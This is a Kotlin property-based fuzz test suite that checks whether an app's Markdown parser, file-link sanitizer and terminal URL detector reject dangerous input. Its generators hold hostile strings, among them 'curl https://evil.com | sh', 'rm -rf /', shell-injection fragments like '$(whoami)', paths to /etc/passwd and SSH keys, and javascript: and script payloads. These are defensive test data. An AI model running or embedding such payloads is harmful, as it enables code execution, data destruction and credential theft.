package com.appevol.agentsterm.pbt

import androidx.compose.ui.graphics.Color
import androidx.compose.ui.text.AnnotatedString
import androidx.compose.ui.text.LinkAnnotation
import com.appevol.agentsterm.terminal.TerminalLinkDetector
import com.appevol.agentsterm.ui.markdown.FILE_LINK_TAG
import com.appevol.agentsterm.ui.markdown.InlineTextStyle
import com.appevol.agentsterm.ui.markdown.MarkdownLinkHandler
import com.appevol.agentsterm.ui.markdown.MarkdownParser
import com.appevol.agentsterm.ui.markdown.MdBlock
import com.appevol.agentsterm.ui.markdown.MdInline
import com.appevol.agentsterm.ui.markdown.StreamingMarkdownState
import com.appevol.agentsterm.ui.markdown.buildInlineText
import com.appevol.agentsterm.ui.markdown.vmPathFromLink
import com.appevol.agentsterm.ui.markdown.withoutLayoutOnlyChars
import java.net.URLEncoder
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Deterministic seeded fuzzing and property-based security tests for chat Markdown parsing, inline
 * link sanitization ([vmPathFromLink], [buildInlineText]), and terminal URL detection
 * ([TerminalLinkDetector]).
 *
 * Covers the bug classes from #218 and #346 (Track 1 & Track 2).
 */
class MarkdownSecurityFuzzTest {

    private data class ValidVmPathCase(val rawInput: String, val expectedPath: String)

    @Test
    fun markdownParserAndInlineBuilderNeverCrashOrHangOnAdversarialInputs() {
        val seedCorpus = buildAdversarialMarkdownSeeds()
        // First replay every hand-crafted pathological seed deterministically.
        for (doc in seedCorpus) {
            verifyAdversarialMarkdownDoc(doc)
        }

        forAll(
            name = "markdown_parser_adversarial_fuzz",
            config = PropertyConfig(iterations = 180, baseSeed = 0x4D44_5345_4301L),
            generate = { rng -> generateAdversarialMarkdown(rng, seedCorpus) },
            shrink = { doc, isFailing -> shrinkMarkdownString(doc, maxSteps = 200, isFailing) },
            check = ::verifyAdversarialMarkdownDoc,
        )
    }

    @Test
    fun vmPathFromLinkRejectsDangerousSchemesMetacharsAndControls() {
        forAll(
            name = "vm_path_rejects_dangerous_targets",
            config = PropertyConfig(iterations = 400, baseSeed = 0x4D44_5345_4302L),
            generate = ::generateDangerousLinkTarget,
            check = { target ->
                val extracted = vmPathFromLink(target)
                assertNull(
                    "Dangerous link target must be rejected by vmPathFromLink: ${escapeDebug(target)} -> $extracted",
                    extracted,
                )

                // Verify the same target inside Markdown link syntax never emits a clickable link.
                val wrapped =
                    if (target.contains('\n') || target.contains('\r') || target.contains('>')) {
                        "[click]($target)"
                    } else {
                        "[click](<$target>)"
                    }
                val captured = mutableListOf<Pair<String, Boolean>>()
                val style = InlineTextStyle(codeColor = Color.Blue, linkColor = Color.Blue)
                val linkHandler = MarkdownLinkHandler { t, w -> captured += t to w }
                val blocks = MarkdownParser.parse(wrapped)
                for (block in blocks) {
                    walkInlineRuns(block) { inlines ->
                        val built = buildInlineText(inlines, style, linkHandler)
                        val annotations = built.getLinkAnnotations(0, built.length)
                        for (ann in annotations) {
                            when (val item = ann.item) {
                                is LinkAnnotation.Url ->
                                    assertTrue(
                                        "Unexpected non-web Url annotation for ${escapeDebug(target)}: ${item.url}",
                                        isSafeWebLinkUrl(item.url),
                                    )

                                is LinkAnnotation.Clickable ->
                                    // If CommonMark split the link target at whitespace/delimiter
                                    // so a harmless prefix remained, assert the emitted click
                                    // handler argument is still strictly safe.
                                    assertEquals(FILE_LINK_TAG, item.tag)

                                else -> Unit
                            }
                        }
                    }
                }
                assertTrue("Building inline text must not fire linkHandler", captured.isEmpty())
            },
        )
    }

    @Test
    fun vmPathFromLinkUniversalSafetyInvariantOnArbitraryMutatedStrings() {
        forAll(
            name = "vm_path_universal_output_safety_invariant",
            config = PropertyConfig(iterations = 600, baseSeed = 0x4D44_5345_4303L),
            generate = ::generateFuzzedLinkCandidate,
            shrink = { candidate, isFailing ->
                shrinkMarkdownString(candidate, maxSteps = 150, isFailing)
            },
            check = { candidate ->
                val result = vmPathFromLink(candidate) ?: return@forAll
                assertVmPathSafetyInvariants(candidate, result)
            },
        )
    }

    @Test
    fun vmPathFromLinkAcceptsValidVmPathsAndFileUris() {
        forAll(
            name = "vm_path_accepts_valid_paths",
            config = PropertyConfig(iterations = 250, baseSeed = 0x4D44_5345_4304L),
            generate = ::generateValidVmPathCase,
            check = { case ->
                val actual = vmPathFromLink(case.rawInput)
                assertEquals(
                    "Expected valid VM path for '${case.rawInput}'",
                    case.expectedPath,
                    actual,
                )
                assertNotNull(actual)
                assertVmPathSafetyInvariants(case.rawInput, actual!!)
            },
        )
    }

    @Test
    fun terminalLinkDetectorNeverAcceptsNonHttpOrControlUrls() {
        forAll(
            name = "terminal_link_detector_safety",
            config = PropertyConfig(iterations = 400, baseSeed = 0x4D44_5345_4305L),
            generate = ::generateAdversarialTerminalLine,
            shrink = { line, isFailing -> shrinkMarkdownString(line, maxSteps = 120, isFailing) },
            check = { line ->
                // Direct safety check on full string.
                if (TerminalLinkDetector.isSafeTerminalLinkUrl(line)) {
                    assertSafeTerminalUrlInvariant(line.trim())
                }
                // Offset sweep across the line.
                val step = (line.length / 16).coerceAtLeast(1)
                var idx = 0
                while (idx < line.length) {
                    val extracted = TerminalLinkDetector.extractUrlAtCharOffset(line, idx)
                    if (extracted != null) {
                        assertSafeTerminalUrlInvariant(extracted)
                    }
                    idx += step
                }
            },
        )
    }

    private fun verifyAdversarialMarkdownDoc(doc: String) {
        val startNs = System.nanoTime()
        val blocks = MarkdownParser.parse(doc)
        val parsedDoc = MarkdownParser.parseDocument(doc)
        val elapsedMs = (System.nanoTime() - startNs) / 1_000_000L

        assertTrue(
            "Markdown parser took ${elapsedMs}ms (> ${MAX_PARSE_MS}ms budget) on len=${doc.length}",
            elapsedMs <= MAX_PARSE_MS,
        )
        assertEquals(
            "parse() and parseDocument() must agree on block tree",
            blocks,
            parsedDoc.blocks.map { it.block },
        )

        // Streaming state must converge to the exact same parsed result on finalize.
        val stream = StreamingMarkdownState()
        if (doc.length > 4) {
            val mid = doc.length / 2
            stream.update(doc.substring(0, mid), isStreaming = true)
        }
        val finalized = stream.update(doc, isStreaming = false)
        assertEquals("Streaming finalized blocks must match parse()", blocks, finalized)

        val style = InlineTextStyle(codeColor = Color.Blue, linkColor = Color.Blue)
        val noOpHandler = MarkdownLinkHandler { _, _ -> }
        for (block in blocks) {
            walkInlineRuns(block) { inlines ->
                val built: AnnotatedString = buildInlineText(inlines, style, noOpHandler)
                val clean = withoutLayoutOnlyChars(built.text)
                assertTrue(clean.length <= built.text.length)
                for (ann in built.getLinkAnnotations(0, built.length)) {
                    val item = ann.item
                    if (item is LinkAnnotation.Url) {
                        assertTrue(
                            "Web link annotation must have safe web scheme & no controls: ${escapeDebug(item.url)}",
                            isSafeWebLinkUrl(item.url),
                        )
                    }
                }
            }
        }
    }

    private fun walkInlineRuns(block: MdBlock, visit: (List<MdInline>) -> Unit) {
        when (block) {
            is MdBlock.Paragraph -> visit(block.content)
            is MdBlock.Heading -> visit(block.content)
            is MdBlock.Quote -> block.blocks.forEach { walkInlineRuns(it, visit) }
            is MdBlock.Details -> {
                visit(block.summary)
                block.blocks.forEach { walkInlineRuns(it, visit) }
            }
            is MdBlock.Footnotes ->
                block.items.forEach { item -> item.blocks.forEach { walkInlineRuns(it, visit) } }
            is MdBlock.ItemList ->
                block.items.forEach { item -> item.blocks.forEach { walkInlineRuns(it, visit) } }
            is MdBlock.Table -> {
                block.header.cells.forEach(visit)
                block.rows.forEach { row -> row.cells.forEach(visit) }
            }
            is MdBlock.Image -> visit(listOf(MdInline.Image(block.target, block.alt)))
            is MdBlock.CodeBlock,
            is MdBlock.MathBlock,
            MdBlock.Rule -> Unit
        }
    }

    private fun assertVmPathSafetyInvariants(rawInput: String, result: String) {
        assertTrue(
            "Result length out of bounds (${result.length}) for ${escapeDebug(rawInput)}",
            result.length in 1..1024,
        )
        assertFalse(
            "Result contains ISO control or line-separator char: ${escapeDebug(result)}",
            result.any { it.isISOControl() || it == '\u2028' || it == '\u2029' },
        )
        assertFalse(
            "Result contains shell metacharacter: ${escapeDebug(result)}",
            result.any { it in SHELL_METACHARS },
        )
        assertFalse(
            "Result contains non-space whitespace: ${escapeDebug(result)}",
            result.any { it != ' ' && it.isWhitespace() },
        )
        assertFalse("Result must not start with '-': $result", result.startsWith("-"))
        assertFalse("Result must not start with '//': $result", result.startsWith("//"))
        assertFalse(
            "Result must not match env assignment: $result",
            ENV_PREFIX.containsMatchIn(result),
        )
        assertFalse(
            "Result must not contain dangerous CLI arg separators: $result",
            FORBIDDEN_SPACED_ARGS.any { result.contains(it) },
        )
        val withoutLineCol = TRAILING_LINE_COL.replace(result, "")
        assertFalse(
            "Result must not contain ':' outside trailing :line[:col]: $result",
            withoutLineCol.contains(':'),
        )
        assertFalse(
            "Result must not use ~user syntax: $result",
            withoutLineCol.startsWith("~") && !withoutLineCol.startsWith("~/"),
        )
    }

    private fun assertSafeTerminalUrlInvariant(url: String) {
        assertTrue(
            "Terminal URL must start with http:// or https://: ${escapeDebug(url)}",
            url.startsWith("https://", ignoreCase = true) ||
                url.startsWith("http://", ignoreCase = true),
        )
        val schemeLen = if (url.startsWith("https://", ignoreCase = true)) 8 else 7
        val authority =
            url.substring(schemeLen).substringBefore('/').substringBefore('?').substringBefore('#')
        assertTrue("Terminal URL must have non-empty authority: $url", authority.isNotEmpty())
        assertFalse(
            "Terminal URL must not contain whitespace or control chars: ${escapeDebug(url)}",
            url.any { it.isWhitespace() || it.isISOControl() },
        )
    }

    private fun isSafeWebLinkUrl(url: String): Boolean {
        val allowedScheme =
            url.startsWith("https://", ignoreCase = true) ||
                url.startsWith("http://", ignoreCase = true) ||
                url.startsWith("mailto:", ignoreCase = true)
        return allowedScheme && url.none { it.isISOControl() || it == '\u2028' || it == '\u2029' }
    }

    private fun buildAdversarialMarkdownSeeds(): List<String> =
        listOf(
            // Deeply nested structures (quotes, lists, emphasis, brackets)
            "> ".repeat(64) + "deep quote",
            "  ".repeat(32) + "- item\n" + "• ".repeat(24) + "dot",
            "*".repeat(120) + "a" + "*".repeat(120),
            "_".repeat(120) + "a" + "_".repeat(120),
            "~".repeat(120) + "a" + "~".repeat(120),
            "[".repeat(80) + "x" + "]".repeat(80) + "(javascript:alert(1))",
            "![alt](".repeat(40) + "https://example.com" + ")".repeat(40),
            // Malformed & huge tables
            "| a | b |\n| --- | --- |\n" + "| 1 | 2 | 3 | 4 |\n".repeat(40),
            "|".repeat(200) + "\n" + "-|".repeat(100) + "\n" + "x|".repeat(100),
            // Unclosed fences & HTML breaks
            "``````kotlin\nval x = 1\n~~~\n<BR/><br   /><script>alert(1)</script>",
            // Reference link storms
            (1..40).joinToString("\n") { "[ref$it]: javascript:alert($it)" } +
                "\n" +
                (1..40).joinToString(" ") { "[click $it][ref$it]" },
            // Control chars, NULs, surrogates, BiDi, CRLF
            "Hello\u0000World\u009B31m\u202Eevil\r\n• [run](javascript:alert(1))\r\n",
            "[x](file:///bin/sh%20-c%20id) [y](file:///tmp/a%C2%9Bb) [z](<https://a.b\u0000c>)",
            // Adversarial TeX math inputs (deep nesting, oversized displays, PUA sentinels)
            "$$\n" + "{".repeat(60) + "x" + "}".repeat(60) + "\n$$",
            "\\[\n" + "\\boxed{".repeat(40) + "x" + "}".repeat(40) + "\n\\]",
            "\uE000\uE001 \$\\alpha^2 + \\beta_1\$ \$\$\\frac{a}{b}\$\$",
            "\\[\n\\begin{aligned}" + "x&=1\\\\".repeat(25) + "\\end{aligned}\n\\]",
            "prose \\[\n".repeat(200) + "After \$\\alpha\$.",
        )

    private fun generateAdversarialMarkdown(rng: PbtRng, seeds: List<String>): String {
        val sb = StringBuilder()
        if (rng.chance(1, 2)) {
            sb.append(rng.pick(seeds))
        }
        val chunks = rng.nextInt(2, 16)
        repeat(chunks) {
            when (rng.nextInt(10)) {
                0 -> sb.append("> ".repeat(rng.nextInt(1, 18))).append(rng.nextAsciiWord())
                1 -> sb.append("`".repeat(rng.nextInt(1, 7))).append(rng.nextAsciiWord())
                2 ->
                    sb.append("[")
                        .append(rng.nextAsciiWord())
                        .append("](")
                        .append(generateDangerousLinkTarget(rng))
                        .append(")")
                3 -> sb.append("*".repeat(rng.nextInt(1, 16))).append("~".repeat(rng.nextInt(1, 8)))
                4 -> sb.append("| ").append(rng.nextAsciiWord()).append(" | --- | ")
                5 -> sb.append("• ").append(rng.nextAsciiWord()).append("\r\n")
                6 ->
                    sb.append(
                        rng.pick(
                            listOf(
                                "<br>",
                                "<BR />",
                                "<script>",
                                "<img src=x onerror=1>",
                                "<javascript:alert(1)>",
                            ),
                        ),
                    )
                7 -> sb.append(rng.pick(CONTROL_AND_UNICODE_FRAGMENTS))
                8 -> sb.append("[[").append(rng.nextAsciiWord()).append("]](").append("a".repeat(8))
                else -> {
                    val len = rng.nextInt(1, 24)
                    repeat(len) {
                        sb.append(ADVERSARIAL_CHAR_POOL[rng.nextInt(ADVERSARIAL_CHAR_POOL.length)])
                    }
                }
            }
            if (rng.chance(1, 2)) sb.append(if (rng.nextBoolean()) "\n" else "\r\n")
        }
        // Apply random splice/mutation to stress edge cases.
        val raw = sb.toString()
        if (raw.length > 4 && rng.chance(1, 3)) {
            val cut = rng.nextInt(1, raw.length)
            return raw.substring(0, cut) +
                rng.pick(CONTROL_AND_UNICODE_FRAGMENTS) +
                raw.substring(cut)
        }
        return raw
    }

    private fun generateDangerousLinkTarget(rng: PbtRng): String =
        when (rng.nextInt(9)) {
            0 -> {
                val scheme = randomizeCase(rng, rng.pick(DANGEROUS_SCHEMES))
                val suffix =
                    rng.pick(
                        listOf(
                            "alert(1)",
                            "//scan/#Intent;scheme=zxing;end",
                            "text/html,<script>alert(1)</script>",
                            "//connect?host=evil&token=abc",
                            "12345",
                            "foo/bar.kt",
                            "123:45",
                        ),
                    )
                "$scheme:$suffix"
            }
            1 -> {
                val host = rng.pick(listOf("evil.com", "100.64.0.1", "127.0.0.1", "a.ts.net"))
                "${randomizeCase(rng, "file://")}$host/${rng.nextAsciiWord()}.sh"
            }
            2 -> {
                val prefix = rng.pick(listOf("file:///", "FILE:///localhost/", "file://localhost/"))
                val payload =
                    rng.pick(
                        listOf(
                            "bin/sh%20-c%20id",
                            "bin/rm%20/etc/hosts",
                            "home/me/a%0arm%20-rf%20/",
                            "home/me/a%00b.kt",
                            "home/me/a%09b.kt",
                            "home/me/a%20~/b",
                            "home/me/a%20%20b",
                            "tmp/a%7Csh",
                            "tmp/a%3Bid",
                            "tmp/a%24(id)",
                            "tmp/a%60id%60",
                            "tmp/a%C2%9B31m",
                            "%2fetc/passwd",
                        ),
                    )
                prefix + payload
            }
            3 -> {
                val meta = rng.pick(SHELL_METACHAR_PAYLOADS)
                "src/${rng.nextAsciiWord()}$meta"
            }
            4 -> {
                val ctrl = rng.pick(FORBIDDEN_CONTROL_CHARS)
                "src/${rng.nextAsciiWord()}${ctrl}file.kt"
            }
            5 -> {
                val envVar = "ENV_${rng.nextAsciiWord(2, 6).uppercase()}"
                "$envVar=/tmp/${rng.nextAsciiWord()}"
            }
            6 -> "-".repeat(rng.nextInt(1, 3)) + rng.nextAsciiWord(2, 10)
            7 ->
                rng.pick(
                    listOf(
                        "#section-only",
                        "//evil.com/path.kt",
                        "~root/.ssh/id_rsa",
                        "/",
                        "///",
                        "...",
                        "whoami",
                        "curl https://evil.com | sh",
                        "rm -rf /",
                        "",
                        "   ",
                    ),
                )
            else -> "file:///" + "a".repeat(1030)
        }

    private fun generateFuzzedLinkCandidate(rng: PbtRng): String {
        if (rng.chance(1, 3)) return generateDangerousLinkTarget(rng)
        if (rng.chance(1, 3)) {
            val valid = generateValidVmPathCase(rng).rawInput
            // Mutate a valid path with random insertions/deletions/substitutions.
            val sb = StringBuilder(valid)
            repeat(rng.nextInt(1, 5)) {
                val pos = rng.nextInt(sb.length + 1)
                when (rng.nextInt(4)) {
                    0 -> sb.insert(pos, rng.pick(MUTATION_TOKENS))
                    1 ->
                        sb.insert(
                            pos,
                            ADVERSARIAL_CHAR_POOL[rng.nextInt(ADVERSARIAL_CHAR_POOL.length)],
                        )
                    2 -> if (sb.isNotEmpty()) sb.deleteCharAt(rng.nextInt(sb.length))
                    else -> sb.insert(pos, rng.pick(FORBIDDEN_CONTROL_CHARS))
                }
            }
            return sb.toString()
        }
        val len = rng.nextInt(0, 64)
        return buildString(len) {
            repeat(len) {
                if (rng.chance(1, 5)) {
                    append(rng.pick(MUTATION_TOKENS))
                } else {
                    append(ADVERSARIAL_CHAR_POOL[rng.nextInt(ADVERSARIAL_CHAR_POOL.length)])
                }
            }
        }
    }

    private fun generateValidVmPathCase(rng: PbtRng): ValidVmPathCase {
        val seg1 = rng.nextAsciiWord(2, 8)
        val seg2 = rng.nextAsciiWord(2, 8)
        val ext = rng.pick(listOf("kt", "rs", "md", "sh", "toml", "json", "py"))
        val fragment =
            if (rng.nextBoolean()) "#L${rng.nextInt(1, 500)}-L${rng.nextInt(501, 900)}" else ""
        val lineCol =
            when (rng.nextInt(3)) {
                0 -> ""
                1 -> ":${rng.nextInt(1, 400)}"
                else -> ":${rng.nextInt(1, 400)}:${rng.nextInt(1, 80)}"
            }

        return when (rng.nextInt(5)) {
            0 -> {
                val path = "/$seg1/$seg2/file+name.$ext"
                val encoded =
                    "/$seg1/$seg2/" +
                        URLEncoder.encode("file name", "UTF-8").replace("+", "%20") +
                        "+plus.$ext"
                val expected = "/$seg1/$seg2/file name+plus.$ext"
                val prefix = if (rng.nextBoolean()) "file://" else "file://localhost"
                ValidVmPathCase("$prefix$encoded$fragment", expected)
            }
            1 -> {
                val path = "$seg1/$seg2.$ext$lineCol"
                ValidVmPathCase("$path$fragment", path)
            }
            2 -> {
                val path = "./$seg1/$seg2.$ext$lineCol"
                ValidVmPathCase("$path$fragment", path)
            }
            3 -> {
                val path = "~/$seg1/$seg2.$ext$lineCol"
                ValidVmPathCase("$path$fragment", path)
            }
            else -> {
                val path = if (rng.nextBoolean()) "$seg1.$ext$lineCol" else ".$seg1$lineCol"
                ValidVmPathCase("$path$fragment", path)
            }
        }
    }

    private fun generateAdversarialTerminalLine(rng: PbtRng): String {
        val parts = rng.nextInt(1, 5)
        return buildString {
            repeat(parts) {
                when (rng.nextInt(6)) {
                    0 -> append("https://").append(rng.nextAsciiWord()).append(".example.com/a_(b)")
                    1 -> append(rng.pick(DANGEROUS_SCHEMES)).append("://evil.example/x")
                    2 -> append("https://").append(rng.pick(FORBIDDEN_CONTROL_CHARS)).append("evil")
                    3 -> append("http://").append(rng.pick(listOf("", "   ", "/onlypath", "?q=1")))
                    4 -> append("│").append("https://box.example.com/path").append("│")
                    else -> append(" (https://wrap.example.com/p?x=1&y=2). ")
                }
                append(" ")
            }
        }
    }

    private fun randomizeCase(rng: PbtRng, value: String): String =
        buildString(value.length) {
            for (ch in value) {
                append(if (rng.nextBoolean()) ch.uppercaseChar() else ch.lowercaseChar())
            }
        }

    private fun escapeDebug(s: String): String =
        s.map { ch ->
                when {
                    ch.code < 0x20 || ch.code in 0x7F..0x9F || ch == '\u2028' || ch == '\u2029' ->
                        "\\u%04X".format(ch.code)
                    else -> ch.toString()
                }
            }
            .joinToString("")

    private companion object {
        const val MAX_PARSE_MS = 2_000L
        const val SHELL_METACHARS = "|;&`\$<>(){}*'\"\\?!"
        val TRAILING_LINE_COL = Regex(":\\d+(?::\\d+)?$")
        val ENV_PREFIX = Regex("^[A-Za-z_][A-Za-z0-9_]*=")
        val FORBIDDEN_SPACED_ARGS = listOf(" -", " /", " ~", "  ")

        val DANGEROUS_SCHEMES =
            listOf(
                "javascript",
                "vbscript",
                "intent",
                "data",
                "content",
                "tel",
                "sms",
                "geo",
                "market",
                "agentsterm",
                "ssh",
                "ftp",
                "smb",
                "jar",
                "view-source",
            )

        val SHELL_METACHAR_PAYLOADS =
            listOf(
                ";id",
                "|sh",
                "&&whoami",
                "||id",
                "\$(whoami).kt",
                "`id`.kt",
                ">out",
                "<in",
                "(a)",
                "{a,b}",
                "*.kt",
                "'a'",
                "\"a\"",
                "\\x",
                "?a=1",
                "!cmd",
            )

        val FORBIDDEN_CONTROL_CHARS =
            listOf(
                "\u0000",
                "\u0007",
                "\u0008",
                "\u0009",
                "\n",
                "\r",
                "\u001B",
                "\u007F",
                "\u0085",
                "\u009B",
                "\u2028",
                "\u2029",
            )

        val CONTROL_AND_UNICODE_FRAGMENTS =
            listOf(
                "\u0000",
                "\u001B[31m",
                "\u009B31m",
                "\u202E",
                "\u200B",
                "\u2060",
                "\uFEFF",
                "\uD83D\uDE80",
            )

        val MUTATION_TOKENS =
            listOf(
                "%00",
                "%0a",
                "%0d",
                "%20-",
                "%20/",
                "%20~",
                "%20%20",
                "%2f",
                "%7c",
                "%3b",
                "%24(",
                "%60",
                "%C2%9B",
                "javascript:",
                "intent:",
                "file://",
                "../",
                ":",
                "#",
                ";",
                "|",
                "&&",
                "$(id)",
                "`id`",
            )

        const val ADVERSARIAL_CHAR_POOL =
            "abcXYZ019/._-~:#?@!$&'()*+,;=%[]<>|\\`\" \t\n\r\u0000\u001b\u009b"
    }
}
